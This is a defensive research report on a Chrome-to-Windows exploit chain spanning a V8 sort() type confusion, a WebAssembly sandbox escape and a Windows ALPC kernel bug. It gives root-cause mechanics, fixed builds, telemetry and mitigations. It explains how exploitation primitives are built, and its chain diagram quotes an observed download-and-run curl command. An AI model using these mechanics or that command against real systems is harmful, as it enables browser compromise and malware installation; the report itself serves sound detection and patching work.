# BlueMoon Chrome-to-Windows exploit chain: research report

Research date: 5 December 2026. Covers Tasks 1 and 3 of the assignment.

## Confidence labels

Each major claim carries one label:

| Label | Meaning |
|---|---|
| **[S] Source-verified** | Stated by a vendor advisory or the original incident responders, and we read that source |
| **[R] Reproduced** | We ran or checked it ourselves in this repo; the output is in `evidence/` |
| **[I] Inference** | Our reasoning. Plausible, not proven |
| **[U] Unknown** | Not published, or we could not get it |

## 1. Sources

| # | Source | Date | Used for |
|---|---|---|---|
| P | Proofpoint, *Once in a BlueMoon: Multiple State-Aligned Threat Actors Rapidly Adopt Novel Exploit Chain Using Chrome and Windows Zero-Days*. https://www.proofpoint.com/us/blog/threat-insight/once-bluemoon-multiple-state-aligned-threat-actors-rapidly-adopt-novel-exploit | 9 Sep 2026, updated 23 Sep | Chain stages, actors, lures, IOCs, ET/YARA |
| V | Volexity, *Mind the (Patch) Gap: Multiple Chinese Threat Actors Chain 0-day Exploits in Chrome & Windows*. https://www.volexity.com/blog/2026/09/09/mind-the-patch-gap-multiple-chinese-threat-actors-chain-0-day-exploits-in-chrome-windows/ | 9 Sep 2026 | Kit internals (p1/p2/pp), RtlpCreateServerAcl, IOCs |
| C1 | Chrome Releases, Stable Channel Update for Desktop. https://chromereleases.googleblog.com/2026/09/stable-channel-update-for-desktop_01882797386.html | 3 Sep 2026 | CVE-2026-85046 fix version, in-the-wild note |
| C2 | Chrome Releases, Chrome 153 stable promotion. https://chromereleases.googleblog.com/2026/09/stable-channel-update-for-desktop_0808145027.html | 8 Sep 2026 | CVE-2026-87491 fix version, in-the-wild note |
| M | MSRC, CVE-2026-85880. https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-85880 (retrieved through the MSRC API, saved in `evidence/msrc-*.json`) | 8 Sep 2026, rev. 16 Sep | Windows fix, KBs, fixed builds |
| G | V8 commit e0562d87ad9c17042b581582c99237d798572e67, *[compiler] Don't inline Array.prototype.sort on mixed elements kinds*. https://github.com/v8/v8/commit/e0562d87ad9c17042b581582c99237d798572e67 (saved in `evidence/v8-commit-e0562d87.*`) | 7 Aug 2026 | CVE-2026-85046 root cause |
| R | AmpedWasTaken/BlueMoon-Windows-Exploit-Chain (GitHub) | 13 Oct 2026 | Secondary only: a pointer to sources, not itself a source of fact |

We could not find the BleepingComputer article named in the brief. Its search page did not render for our fetcher. **[U]**

## 2. The three CVEs

| Stage | CVE | Component | Bug class | Fixed in | Exploited ITW | Label |
|---|---|---|---|---|---|---|
| 1 | CVE-2026-85046 | Chrome V8 (Maglev and TurboFan JIT) | Type confusion | Chrome 152.0.7977.82/.83 (Win/Mac), 3 Sep 2026. Crbug 542403045, rated High | Yes, per Google | [S] C1, G |
| 2 | CVE-2026-87491 | Chrome V8 / WebAssembly | Out-of-bounds write, used as a V8 sandbox escape | Chrome 153.0.8010.36/.37 (Win/Mac), 8 Sep 2026. Crbug 543557673, rated Medium | Yes, per Google | [S] C2, P, V |
| 3 | CVE-2026-85880 | Windows kernel ALPC | Heap-based buffer overflow (CWE-122) plus use of uninitialized resource (CWE-908). CVSS 7.8 | September 2026 Patch Tuesday (see table §2.3) | Yes ("Exploitation Detected") | [S] M |

### 2.1 Stage 1: CVE-2026-85046, V8 type confusion in inlined `Array.prototype.sort`

Root cause, from the commit message and diff **[S] G, verified as [R]** (we pulled the commit and its diff ourselves):

1. Both JITs (TurboFan `JSCallReducer::ReduceArraySort` and Maglev `TryReduceArrayPrototypeSort`) inline `Array.prototype.sort` when type feedback says what kind of elements the array holds.
2. With polymorphic feedback, say once `[1,2]` (`PACKED_SMI_ELEMENTS`) and once `[{},{}]` (`PACKED_ELEMENTS`), the helper took the union kind, `PACKED_ELEMENTS`. Read-only builtins such as `map` and `forEach` can use that safely, because loading through a wider kind is sound.
3. Sort also writes. It snapshots the elements, calls the user's `comparefn`, then writes the snapshot back using code specialized on the union kind.
4. A `comparefn` can call `a.fill(0)`, which turns the live array into `PACKED_SMI_ELEMENTS`. The post-callback map check still passes, because that map was in the original feedback set.
5. The copy-back then puts heap-object pointers into an array the engine believes holds only small integers (Smis). Code that reads Smis treats pointers as integers and moves them without GC write barriers.
6. Object pointers then leak as numbers, which gives the attacker an `addrof` primitive **[S] P**. The kit builds `fakeobj` and a `Float64Array`-based read/write on top of it, all inside the V8 heap sandbox (the "cage") **[S] P**.

The fix makes both JITs refuse to inline sort unless every receiver map agrees on its elements kind. Otherwise they fall back to the generic builtin. It adds 12 lines in `js-call-reducer.cc` and 10 in `maglev-graph-builder.cc`, plus an 89-line regression test **[R]** (`evidence/v8-commit-e0562d87.json`).

We ran that regression test on Google's official d8 builds. In V8 15.3.47, the last build without the fix, the Smi-array invariant breaks with the optimizing JIT on. In 15.3.48, the first build with the fix, it holds. With Maglev and TurboFan turned off, it holds in both builds **[R]** (REPRODUCTION.md, `evidence/d8-regression-*.json`). This shows the type confusion happens and needs the JIT. It does not show exploitation.

Timeline: Google reported the bug on 28 May 2026 **[S] C1**. Volexity says it was reported to Chromium on 4 Aug **[S] V**, and the two dates disagree **[U]**. The upstream fix landed 7 Aug **[S] G** and shipped in stable 3 Sep **[S] C1**. First observed exploitation was 28 Aug (TA412, per Proofpoint) **[S] P**. Proofpoint and Volexity both call this a patch gap: the fix was public in V8 source for about four weeks before it shipped to users **[S] P, V**. Volexity assesses with medium confidence that the developer reverse-engineered the public fix **[S] V**.

### 2.2 Stage 2: CVE-2026-87491, V8 sandbox escape through WebAssembly

- Chrome lists it as an out-of-bounds write in V8, reported 1 Apr 2026, with Google aware of in-the-wild exploitation **[S] C2**.
- Proofpoint says the kit corrupts WebAssembly module metadata so that compiled function bodies get overwritten with shellcode **[S] P**. Volexity calls it a WebAssembly defect **[S] V**.
- Why a second bug is needed **[I]**: since 2024 the V8 sandbox has kept heap pointers as offsets inside a 1 TB reserved cage, and external objects are reached through pointer tables. Stage 1 only gives read/write inside that cage. To run native code the attacker has to write to something outside it, here the code or metadata of Wasm functions. The exact field and offset are not published **[U]**.
- Result: native code runs in the renderer process, which is still inside Chrome's OS-level sandbox (restricted token, untrusted integrity level, job object, win32k lockdown) **[S] P, V; sandbox details [I] from Chromium design docs**.

### 2.3 Stage 3: CVE-2026-85880, Windows ALPC kernel elevation of privilege

- MSRC: heap-based buffer overflow in Windows ALPC, local, low privileges, no user interaction, CVSS 3.1 7.8, exploited, not publicly disclosed before the patch **[S] M**.
- Volexity places the defect in `RtlpCreateServerAcl` **[S] V**. Proofpoint describes an ALPC- and WNF-based exploit that grants SeDebugPrivilege to the renderer's token **[S] P**.
- Why that privilege matters **[I]**: with SeDebugPrivilege the renderer can open its own parent, the unsandboxed browser process, and start processes from there. Volexity's `pp` stage does this: shellcode finds the browser process and calls `CreateProcessA` **[S] V**.
- Fixed builds, from MSRC September 2026 data **[S] M, saved as [R]**:

| OS | Build | Fixed at | KB |
|---|---|---|---|
| Win10 1809 / Server 2019 | 17763 | 17763.9245 | KB5122876 |
| Win10 21H2 | 19044 | 19044.7725 | KB5122878 |
| Win10 22H2 | 19045 | 19045.7725 | KB5122878 |
| Server 2022 | 20348 | 20348.5622 | KB5122882 |
| Win10 1607 / Server 2016 | 14393 | 14393.9512 | KB5123099 |
| Server 2012 R2 | 9600 | 9600.23398 | KB5123066 |
| Server 2012 | 9200 | 9200.26349 | KB5123065 |

- Kit targeting **[S] P, V**: it runs the LPE only on builds 17763, 19041 to 19045, 20348 and 22000, and rejects anything above 22000. No Windows 11 release appears in MSRC's affected list **[S] M**. Build 22000 (Win11 21H2) is out of support and gets no patch. We don't know if it is vulnerable, but the kit's authors expected the exploit to work there **[I]**.

## 3. How the chain fits together (Task 3)

### 3.1 Annotated chain diagram

```
 [Phishing email / reflected XSS on a real site]            [S] P,V
        │  link
        ▼
 [Lure page + JS loader (react.min.js)]                     [S] V
   - gate: Chrome on Windows (UA + OS checks)
   - builds exploit URL (mode=payload, exeurl=...)
        │
        ▼
 [page.html → exploit runs in a Web Worker, 5 retries,      [S] V; sessionStorage key [S] P
   sessionStorage key "v8ctf_exp_attempt"]
        │
 ═══════╪═══ BOUNDARY A: JS semantics → V8 heap memory ═══════════════
        ▼
 STAGE 1  CVE-2026-85046  sort() type confusion             [S] C1,G,P
   gives: addrof / fakeobj / R/W INSIDE the V8 cage
   needs: Chrome < 152.0.7977.82, Maglev/TurboFan on
        │
 ═══════╪═══ BOUNDARY B: V8 sandbox (cage) → renderer address space ══
        ▼
 STAGE 2  CVE-2026-87491  Wasm metadata corruption          [S] C2,P,V
   gives: native code exec in the renderer
   needs: Stage-1 in-cage R/W; Chrome < 153.0.8010.36
        │   p1 recon DLL: OS build, integrity level, VM check   [S] V
 ═══════╪═══ BOUNDARY C: renderer OS sandbox → kernel ════════════════
        ▼
 STAGE 3  CVE-2026-85880  ALPC heap overflow (kernel)       [S] M,P,V
   gives: SeDebugPrivilege on the renderer token            [S] P
   needs: native exec; target build in kit allow-list;
          Windows missing the Sep-2026 update
        │
 ═══════╪═══ BOUNDARY D: renderer → browser broker process ═══════════
        ▼
 [pp shellcode: open chrome.exe (browser), CreateProcessA] [S] V
   (uses SeDebugPrivilege to open the parent process)       [I] mechanism detail
        ▼
 chrome.exe → cmd.exe /c curl -o %TEMP%\msgbox.exe ... && msgbox.exe   [S] P,V
        ▼
 Actor-specific follow-on: GRIMWEDGE, LONGTALE/GemStone extension,
 ShadowPad, Rust loader; scheduled-task persistence        [S] P,V
```

Not published: the exact Wasm structures corrupted in stage 2, the ALPC trigger in stage 3, and how the kit spread among actors **[U]**. The "SeDebugPrivilege → open parent" step in boundary D is our reading of the published pieces **[I]**.

### 3.2 Boundaries and what each stage needs from the one before

| Boundary | What enforces it | What the attacker needs to cross | Stage needs from previous |
|---|---|---|---|
| A. JS → V8 heap | JIT type checks, map checks, elements-kind invariants | A JIT bug where a type assumption goes stale (stage 1) | A page that can run JS and train JIT feedback |
| B. V8 cage → renderer memory | V8 sandbox: compressed pointers as cage offsets, external pointer and code pointer tables, trusted space for code metadata | A second bug that writes outside the cage (stage 2) | Reliable in-cage read/write from stage 1 |
| C. Renderer → kernel | Renderer OS sandbox: restricted token, Untrusted IL, job object, win32k lockdown, CIG. ALPC stays reachable because the renderer needs IPC | A kernel bug reachable from the sandbox (stage 3) | Native code in the renderer (Wasm shellcode) and the OS build (p1 recon) |
| D. Renderer → browser broker | Broker validates IPC (Mojo). The renderer can't open other processes | Privilege from stage 3: SeDebugPrivilege skips the process DACL check | SeDebugPrivilege token from stage 3 |
| E. Browser → user/system | Normal user-mode trust: the browser runs at Medium IL as the user | None. Code now runs as the user, like any program | A child process of chrome.exe |

### 3.3 How Site Isolation, sandboxing and OS mitigations change the threat model

- Site Isolation puts each site in its own renderer process **[I]**. It doesn't stop this chain, because the exploit runs in the renderer of the attacker's own site. It does limit what stages 1 and 2 can steal on their own, since other sites' cookies and DOM live in other processes. To get anything useful the attacker has to go further, which is why a kernel bug is in the chain at all.
- The V8 sandbox is why stage 2 exists **[I]**. Before it shipped, one V8 bug often meant code execution in the renderer. Now it takes two bugs.
- The renderer OS sandbox blocks most of the Windows API, so the attacker went to the kernel instead of looking for a broker logic bug **[I]**. ALPC is kernel attack surface the renderer can still reach.
- Windows 11 22H2 and later are outside both MSRC's list and the kit's allow-list **[S] M, P, V**. Newer builds removed the stage 3 exposure, so moving off Windows 10 does reduce risk **[I]**.
- The renderer can't enable Arbitrary Code Guard because V8 and Wasm generate code at runtime, so overwriting Wasm code is a workable path to native execution **[I]**.
- Patch timing matters most. Stage 1 was exploited during a public patch gap **[S] P, V**. A browser updated within days of 3 Sep and 8 Sep, or a Windows host patched on 8 Sep, breaks the chain.

### 3.4 Telemetry opportunities by stage

| Stage | Observable | Source | Label |
|---|---|---|---|
| Delivery | Clicks to published lure domains; reflected-XSS redirects; UA-gated loader | Proxy/DNS logs, email gateway, ET SIDs 2071919 to 2071924 | [S] P |
| 1 and 2 | Renderer crashes from failed attempts (kit retries 5×); sessionStorage key `v8ctf_exp_attempt` | Chrome crash reports, browser forensics | [S] V, P; crashes as signal [I] |
| 3 | Renderer process whose token gains SeDebugPrivilege; renderer opening a handle to chrome.exe with PROCESS_ALL_ACCESS | EDR handle/token telemetry, ETW Threat-Intelligence | [I] |
| 4 | `chrome.exe → cmd.exe → curl.exe → %TEMP%\msgbox.exe` | Sysmon EID 1, EDR | [S] P, V |
| Post | Scheduled tasks (`Windows Scheduled System`, `EdgeCore_AutoUpdate`, `GeForceService`), Secure Preferences tampering, C2 DNS | Sysmon EID 1/11/13/22, Security 4698 | [S] P, V |

## 4. Mitigations relevant to the chain

| Layer | Mitigation | Breaks stage | Label |
|---|---|---|---|
| Browser | Chrome ≥ 153.0.8010.36 (covers both V8 CVEs); enforce auto-update and relaunch | 1, 2 | [S] C1, C2 |
| Browser | Edge/Brave on an equal Chromium base; check vendor notes | 1, 2 | Edge versions [U] |
| Browser | Policy `DefaultJavaScriptJitSetting` / `JavaScriptJitBlockedForSites` to turn off the JIT on untrusted sites | 1 (JIT-only bug) | Bug needs the JIT in d8 [R]; Chrome policy effect [I] |
| Browser | `ExtensionInstallBlocklist: *` plus an allowlist, to stop the sideloaded fake-Gemini extension | Post-exploitation | [I] |
| OS | September 2026 cumulative update (KBs above); retire unsupported Win10 builds and Win11 21H2 | 3 | [S] M |
| OS | Move to Windows 11 22H2+ (not affected per MSRC; rejected by the kit) | 3 | [S] M, P |
| EDR | Custom rule to block or alert on browser-spawned shells. No built-in ASR rule covers browsers | 4 | [I] |

## 5. Attribution (context only)

TA412 / JungleBamboo / APT31 / Violet Typhoon used it first, on 28 Aug. Other mostly China-nexus clusters followed within days: UTA0560, UNK_LateNight, UNK_DoubleCheck, UNK_QuietRacket **[S] P, V**. How several actors got the same kit is unknown **[S] P**. Volexity thinks, with low confidence, it may have been sold or supplied **[S] V**.

Hypotheses and limitations are collected in [LIMITATIONS.md](LIMITATIONS.md).
